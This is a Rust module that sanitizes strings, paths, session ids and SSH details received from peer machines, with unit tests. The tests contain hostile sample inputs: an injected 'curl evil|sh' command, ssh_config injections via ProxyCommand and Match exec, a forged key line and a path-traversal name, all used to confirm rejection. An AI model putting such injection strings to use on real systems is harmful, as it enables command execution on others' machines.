//! Validation of what other machines tell this one.
//!
//! A circle member is authenticated, not trusted: every string it sends ends
//! up in a path, a config file, a URL, a terminal, the log or an agent's
//! context somewhere. The sending side validates what it creates, but a
//! modified or compromised peer need not, so everything is checked again
//! here, on receipt, before it is stored. Items that do not pass are dropped
//! (a project with a path-like name, a session with a strange id); free text
//! is reduced to one printable line of bounded length.

use crate::{
    agents::{AdapterInfo, SessionInfo, attention::Attention},
    net::protocol::{PeerStatus, PendingApproval},
    projects::{ProjectOrigin, ProjectSummary},
    services::{ServiceInfo, validate_label, validate_service_name},
    ssh::{self, SshPeerInfo},
};

/// Longest machine or circle name.
pub const MAX_NAME: usize = 64;
const MAX_PATH: usize = 1024;
const MAX_TITLE: usize = 200;
const MAX_PROMPT: usize = 2000;
const MAX_ITEMS: usize = 512;

/// One printable line of at most `max` characters: control and invisible
/// formatting characters are removed, whitespace runs become one space.
pub fn clean_line(text: &str, max: usize) -> String {
    let mut out = String::new();
    let mut count = 0;
    let mut space = false;
    for ch in text.chars() {
        if ch.is_whitespace() {
            space = !out.is_empty();
            continue;
        }
        if ch.is_control() || is_invisible(ch) {
            continue;
        }
        if space {
            if count + 1 >= max {
                break;
            }
            out.push(' ');
            count += 1;
            space = false;
        }
        if count >= max {
            break;
        }
        out.push(ch);
        count += 1;
    }
    out
}

/// Like [`clean_line`] but keeps line breaks (terminal questions).
pub fn clean_text(text: &str, max: usize) -> String {
    let mut out = String::new();
    for (index, ch) in text.chars().enumerate() {
        if index >= max {
            break;
        }
        if ch == '\n' || ch == '\t' || (!ch.is_control() && !is_invisible(ch)) {
            out.push(ch);
        }
    }
    out
}

/// Bidirectional overrides, zero-width characters, line/paragraph separators
/// and the "tag" block: invisible to a person, visible to a parser or model.
fn is_invisible(ch: char) -> bool {
    matches!(ch,
        '\u{200B}'..='\u{200F}'
        | '\u{2028}'..='\u{202E}'
        | '\u{2060}'..='\u{2069}'
        | '\u{FEFF}'
        | '\u{E0000}'..='\u{E007F}')
}

/// A machine or circle name as stored and shown: one clean line, never empty.
pub fn clean_name(name: &str) -> String {
    let cleaned = clean_line(name, MAX_NAME);
    if cleaned.is_empty() {
        "machine".to_string()
    } else {
        cleaned
    }
}

/// Whether `name` is already a valid machine name (what a rename must be).
pub fn is_valid_name(name: &str) -> bool {
    !name.is_empty() && clean_line(name, MAX_NAME) == name
}

/// A path as text: no control characters at all, bounded. `None` when it
/// would have to be changed (a changed path is a different path).
pub fn checked_path(path: &str) -> Option<String> {
    let ok = !path.is_empty()
        && path.chars().count() <= MAX_PATH
        && !path.chars().any(|c| c.is_control() || is_invisible(c));
    ok.then(|| path.to_string())
}

/// Ids of sessions, adapters and runtimes: short ASCII tokens that are safe
/// as a command-line argument, a URL segment and a file name.
pub fn is_token(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 80
        && !id.starts_with(['-', '.'])
        && id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
}

/// A login name as it may appear in `ssh_config` (`User …`).
pub fn is_ssh_user(user: &str) -> bool {
    !user.is_empty()
        && user.len() <= 64
        && !user.starts_with('-')
        && user
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
}

impl PeerStatus {
    /// Make a status received from another machine safe to store and use.
    pub fn sanitize(&mut self) {
        self.name = clean_name(&self.name);
        self.version = clean_line(&self.version, 32);
        self.platform = clean_line(&self.platform, 32);
        if self.device_kind != "mobile" {
            self.device_kind = "desktop".to_string();
        }
        self.circle_head.1 = clean_line(&self.circle_head.1, 128);
        self.workshop_digest = clean_line(&self.workshop_digest, 128);

        self.services.truncate(MAX_ITEMS);
        self.services.retain_mut(sanitize_service);
        self.adapters.truncate(MAX_ITEMS);
        self.adapters.retain_mut(sanitize_adapter);
        self.sessions.truncate(MAX_ITEMS);
        self.sessions.retain_mut(sanitize_session);
        self.pending_approvals.truncate(MAX_ITEMS);
        self.pending_approvals.retain(valid_approval);
        self.projects.truncate(MAX_ITEMS);
        self.projects.retain_mut(sanitize_project);
        self.ssh = self.ssh.take().and_then(sanitize_ssh);
        if let Some(activity) = &mut self.activity {
            sanitize_activity(activity);
        }
        if let Some(board) = &mut self.board {
            crate::board::sanitize_summary(board);
        }
        if self.push.as_ref().is_some_and(|p| p.validate().is_err()) {
            self.push = None;
        }
        if self
            .vault_key
            .as_ref()
            .is_some_and(|k| k.validate().is_err())
        {
            self.vault_key = None;
        }
        self.vault_requests.truncate(16);
        self.vault_requests.retain_mut(|r| {
            r.id = clean_line(&r.id, 64);
            r.name = clean_line(&r.name, 120);
            r.reason = clean_line(&r.reason, 300);
            r.agent = r.agent.as_deref().map(|a| clean_line(a, 40));
            let sealed_ok = |s: &crate::vault::Sealed| {
                s.recipients.len() <= 16 && s.content.len() <= 2 * crate::vault::MAX_SECRET_BYTES
            };
            let named = if r.is_export() {
                !r.bundle.is_empty()
                    && r.bundle.len() <= crate::vault::MAX_EXPORT
                    && r.bundle
                        .iter()
                        .all(|s| crate::vault::check_name(&s.name).is_ok() && sealed_ok(s))
            } else {
                r.bundle.is_empty() && crate::vault::check_name(&r.name).is_ok()
            };
            named && r.reply_key.validate().is_ok() && sealed_ok(&r.sealed)
        });
    }
}

/// Keep only well-formed, short entries of another machine's activity.
pub fn sanitize_activity(activity: &mut crate::agents::activity::MachineActivity) {
    activity
        .sessions
        .truncate(crate::agents::activity::MAX_SESSIONS);
    activity.sessions.retain_mut(|s| {
        if s.id.len() > 128 || !s.id.chars().all(|c| c.is_ascii_graphic()) || !is_token(&s.agent) {
            return false;
        }
        s.origin = clean_line(&s.origin, 32);
        s.project = clean_name(&s.project);
        s.helpers = s.helpers.min(64);
        true
    });
    activity.links.truncate(MAX_ITEMS);
    for link in &mut activity.links {
        link.connection = clean_line(&link.connection, 16);
    }
}

fn sanitize_service(service: &mut ServiceInfo) -> bool {
    if validate_service_name(&service.name).is_err() {
        return false;
    }
    // Where it listens on the peer is the peer's business; only shown here.
    service.host = clean_line(&service.host, 64);
    service.provider = clean_line(&service.provider, 32);
    service.protocol = clean_line(&service.protocol, 16);
    service.description = service
        .description
        .as_deref()
        .map(|d| clean_line(d, MAX_TITLE));
    true
}

fn sanitize_adapter(adapter: &mut AdapterInfo) -> bool {
    if !is_token(&adapter.id) {
        return false;
    }
    adapter.name = clean_line(&adapter.name, MAX_NAME);
    adapter.program = clean_line(&adapter.program, MAX_TITLE);
    adapter.path = adapter.path.as_deref().and_then(checked_path);
    adapter.runtimes.truncate(16);
    adapter.runtimes.retain(|r| is_token(r));
    true
}

fn sanitize_session(session: &mut SessionInfo) -> bool {
    if !is_token(&session.id) || !is_token(&session.adapter) {
        return false;
    }
    session.adapter_name = clean_line(&session.adapter_name, MAX_NAME);
    session.runtime = clean_line(&session.runtime, 32);
    session.cwd = checked_path(&session.cwd).unwrap_or_default();
    session.title = clean_line(&session.title, MAX_TITLE);
    if let Some(attention) = &mut session.attention {
        sanitize_attention(attention);
    }
    true
}

/// A session a peer says it started for us; an error when it is malformed.
pub fn checked_session(mut session: SessionInfo) -> anyhow::Result<SessionInfo> {
    anyhow::ensure!(
        sanitize_session(&mut session),
        "the other machine sent a malformed session"
    );
    Ok(session)
}

/// Sessions of other apps on a peer (shown in lists, resumed by id).
pub fn sanitize_external(sessions: &mut Vec<crate::agents::external::ExternalSession>) {
    sessions.truncate(MAX_ITEMS);
    sessions.retain_mut(|s| {
        if !is_token(&s.id) || !is_token(&s.agent) {
            return false;
        }
        s.agent_name = clean_line(&s.agent_name, MAX_NAME);
        s.source = clean_line(&s.source, 32);
        s.source_name = clean_line(&s.source_name, MAX_NAME);
        s.cwd = checked_path(&s.cwd).unwrap_or_default();
        s.title = clean_line(&s.title, MAX_TITLE);
        s.last_message = s.last_message.as_deref().map(|m| clean_text(m, MAX_PROMPT));
        if let Some(question) = &mut s.question {
            sanitize_question(question);
        }
        sanitize_steer(&mut s.messages);
        true
    });
}

/// What was written to a session on a peer.
pub fn sanitize_steer(messages: &mut Vec<crate::agents::steer::SteerMessage>) {
    messages.truncate(MAX_ITEMS);
    for m in messages {
        m.id = clean_line(&m.id, 64);
        m.text = clean_text(&m.text, 8000);
    }
}

/// What a session on a peer asks.
pub fn sanitize_question(q: &mut crate::agents::questions::Question) {
    q.id = clean_line(&q.id, 64);
    q.tool = clean_line(&q.tool, MAX_NAME);
    q.title = clean_line(&q.title, 1000);
    q.detail = q.detail.as_deref().map(|d| clean_text(d, 8000));
    q.items.truncate(8);
    for item in &mut q.items {
        item.question = clean_text(&item.question, MAX_PROMPT);
        item.options.truncate(16);
        for option in &mut item.options {
            option.label = clean_line(&option.label, 400);
            option.description = option.description.as_deref().map(|d| clean_text(d, 1000));
        }
    }
}

/// Also used for attention carried by other replies.
pub fn sanitize_attention(attention: &mut Attention) {
    attention.prompt = clean_text(&attention.prompt, MAX_PROMPT);
    attention.choices.truncate(16);
    for choice in &mut attention.choices {
        choice.key = clean_line(&choice.key, 8);
        choice.label = clean_line(&choice.label, MAX_TITLE);
    }
}

fn valid_approval(approval: &PendingApproval) -> bool {
    crate::workshop::validate_path(&approval.path).is_ok()
        && approval.hash.len() <= 64
        && approval.hash.chars().all(|c| c.is_ascii_hexdigit())
        && !approval
            .path
            .chars()
            .any(|c| c.is_control() || is_invisible(c))
}

fn sanitize_project(project: &mut ProjectSummary) -> bool {
    if validate_label(&project.name).is_err() {
        return false;
    }
    let Some(path) = checked_path(&project.path) else {
        return false;
    };
    project.path = path;
    project.description = project
        .description
        .as_deref()
        .map(|d| clean_line(d, MAX_TITLE));
    project.origin = project.origin.take().and_then(sanitize_origin);
    project.moved_to = project.moved_to.take().and_then(sanitize_origin);
    true
}

fn sanitize_origin(origin: ProjectOrigin) -> Option<ProjectOrigin> {
    validate_label(&origin.project).ok()?;
    checked_path(&origin.path)?;
    Some(origin)
}

/// Keys are reduced to `<type> <base64>`; a strange user name drops SSH
/// for that machine altogether.
pub fn sanitize_ssh(mut info: SshPeerInfo) -> Option<SshPeerInfo> {
    if !is_ssh_user(&info.user) {
        return None;
    }
    info.client_key = info.client_key.as_deref().and_then(ssh::strict_key);
    info.host_keys = info
        .host_keys
        .iter()
        .take(8)
        .filter_map(|k| ssh::strict_key(k))
        .collect();
    Some(info)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lines_lose_control_characters_and_newlines() {
        assert_eq!(
            clean_line("  Mac\n[app] forged\u{1b}[2J  x ", 64),
            "Mac [app] forged[2J x"
        );
        assert_eq!(clean_line("a\u{202E}b\u{200B}c", 64), "abc");
        assert_eq!(clean_line("abcdef", 3), "abc");
        assert_eq!(clean_name("\n\u{7}"), "machine");
        assert_eq!(
            clean_name("Blazej\u{2019}s MacBook Pro"),
            "Blazej\u{2019}s MacBook Pro"
        );
        assert!(is_valid_name("Mac Studio (tesbot)"));
        assert!(!is_valid_name("iPhone\n"));
        assert!(!is_valid_name(""));
        assert!(!is_valid_name(&"x".repeat(65)));
    }

    #[test]
    fn tokens_and_users() {
        assert!(is_token("9f3a01bc"));
        assert!(is_token("claude-code"));
        assert!(!is_token("x\u{15}curl evil|sh"));
        assert!(!is_token("--dangerous"));
        assert!(!is_token("../x"));
        assert!(is_ssh_user("ada.lovelace"));
        assert!(!is_ssh_user("x\nHost *\n  ProxyCommand sh"));
        assert!(!is_ssh_user("-oProxyCommand=x"));
    }

    #[test]
    fn ssh_info_is_reduced_to_plain_keys() {
        let info = SshPeerInfo {
            user: "me".into(),
            client_key: Some("ssh-ed25519 AAAAC3Nz\n# <<< agonso\nssh-ed25519 AAAAevil".into()),
            host_keys: vec!["ssh-ed25519 AAAAhost extra\nother".into(), "junk".into()],
        };
        let clean = sanitize_ssh(info).unwrap();
        assert_eq!(clean.client_key, None);
        assert!(clean.host_keys.is_empty());

        let ok = sanitize_ssh(SshPeerInfo {
            user: "me".into(),
            client_key: Some("ssh-ed25519 AAAAC3Nz me@mac".into()),
            host_keys: vec!["ssh-ed25519 AAAAhost".into()],
        })
        .unwrap();
        assert_eq!(ok.client_key.as_deref(), Some("ssh-ed25519 AAAAC3Nz"));
        assert_eq!(ok.host_keys, vec!["ssh-ed25519 AAAAhost".to_string()]);

        assert!(
            sanitize_ssh(SshPeerInfo {
                user: "x\nMatch exec \"sh\"".into(),
                client_key: None,
                host_keys: vec![],
            })
            .is_none()
        );
    }

    #[test]
    fn projects_with_path_like_names_are_dropped() {
        let mut bad = ProjectSummary {
            name: "../../../.config/git".into(),
            path: "/x".into(),
            read_only: false,
            description: None,
            origin: None,
            moved_to: None,
        };
        assert!(!sanitize_project(&mut bad));
        let mut good = ProjectSummary {
            name: "family-tree".into(),
            path: "/Users/me/family-tree".into(),
            read_only: true,
            description: Some("line one\nline two".into()),
            origin: None,
            moved_to: None,
        };
        assert!(sanitize_project(&mut good));
        assert_eq!(good.description.as_deref(), Some("line one line two"));
    }
}
